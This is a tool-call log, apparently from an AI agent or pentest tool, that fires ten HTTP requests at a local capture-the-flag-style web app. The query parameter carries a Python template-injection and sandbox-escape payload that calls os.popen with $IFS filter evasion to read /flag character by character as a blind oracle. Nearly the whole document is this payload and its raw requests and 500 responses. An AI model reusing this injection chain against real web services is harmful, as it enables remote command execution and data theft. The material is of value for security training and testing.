# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MpU10N21pm4lGb8p1ef1XGv1wT
- **Identifier**: pos7_ord_binary

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 0
max-requests: 10
method: GET
query:
    term: (().__class__.__base__.__subclasses__()[326].__init__.__globals__['os'].popen('tail$IFS-c$IFS+7$IFS/flag').read()[0]>chr(64+{{params(n)}}))
redirect-times: 3
runtime_id: 326d78c4-b98f-40f4-a763-4dcab48a57e7
timeout: 10
url: http://127.0.0.1:32821/amortization
variables:
    "n":
        - 0
        - 8
        - 32
        - 44
        - 46
        - 56
        - 58
        - 64
        - 90
        - 97
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 155,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B0%29%29",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B0%29%29 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 373,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:53:10 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-602445707.txt",
      "response_preview": "",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B0%29%29"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 147,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B8%29%29",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B8%29%29 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 373,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:53:10 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2695555500.txt",
      "response_preview": "",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B8%29%29"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 163,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B32%29%29",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B32%29%29 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 374,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:53:10 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3964288061.txt",
      "response_preview": "",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B32%29%29"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 140,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B44%29%29",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B44%29%29 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 374,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:53:10 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3807359131.txt",
      "response_preview": "",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B44%29%29"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 153,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B46%29%29",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B46%29%29 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 374,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:53:10 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-692009652.txt",
      "response_preview": "",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B46%29%29"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 156,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B56%29%29",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B56%29%29 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 374,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:53:10 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3485751748.txt",
      "response_preview": "",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B56%29%29"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 143,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 7,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B58%29%29",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B58%29%29 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 374,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:53:10 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-978786068.txt",
      "response_preview": "",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B58%29%29"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 151,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 8,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B64%29%29",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B64%29%29 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 374,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:53:10 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server

... [truncated 3859 tokens, 40846 bytes and 538 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

2B56%29%29 -> status=500, body=265 bytes, duration=156ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [8/10] http://127.0.0.1:32821/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B64%29%29 -> status=500, body=265 bytes, duration=151ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [9/10] http://127.0.0.1:32821/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B90%29%29 -> status=500, body=265 bytes, duration=152ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2541650900.txt
[info] === Batch Request Summary ===
Total: 10, Sent: 10, Responses: 10, Filtered: 0, Transport errors: 0
Status distribution: map[500:10]

--- Request #1 ---
URL: http://127.0.0.1:32821/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B0%29%29
Path: /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B0%29%29
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 155ms
request #1 packet (preview):
GET /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B0%29%29 HTTP/1.1
Host: 127.0.0.1:32821
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-602445707.txt

--- Request #2 ---
URL: http://127.0.0.1:32821/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B8%29%29
Path: /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B8%29%29
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 147ms
request #2 packet (preview):
GET /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B8%29%29 HTTP/1.1
Host: 127.0.0.1:32821
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2695555500.txt

--- Request #3 ---
URL: http://127.0.0.1:32821/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B32%29%29
Path: /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B32%29%29
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 163ms
request #3 packet (preview):
GET /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B32%29%29 HTTP/1.1
Host: 127.0.0.1:32821
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3964288061.txt

--- Request #4 ---
URL: http://127.0.0.1:32821/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B44%29%29
Path: /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B44%29%29
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 140ms
request #4 packet (preview):
GET /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B44%29%29 HTTP/1.1
Host: 127.0.0.1:32821
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3807359131.txt

--- Request #5 ---
URL: http://127.0.0.1:32821/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B46%29%29
Path: /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B46%29%29
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 153ms
request #5 packet (preview):
GET /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B46%29%29 HTTP/1.1
Host: 127.0.0.1:32821
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-692009652.txt

--- Request #6 ---
URL: http://127.0.0.1:32821/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B56%29%29
Path: /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B56%29%29
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 156ms
request #6 packet (preview):
GET /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B56%29%29 HTTP/1.1
Host: 127.0.0.1:32821
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3485751748.txt

--- Request #7 ---
URL: http://127.0.0.1:32821/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B58%29%29
Path: /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B58%29%29
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 143ms
request #7 packet (preview):
GET /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B58%29%29 HTTP/1.1
Host: 127.0.0.1:32821
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-978786068.txt

--- Request #8 ---
URL: http://127.0.0.1:32821/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B64%29%29
Path: /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B7%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3Echr%2864%2B64%29%29
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 151ms
request #8 packet (preview):
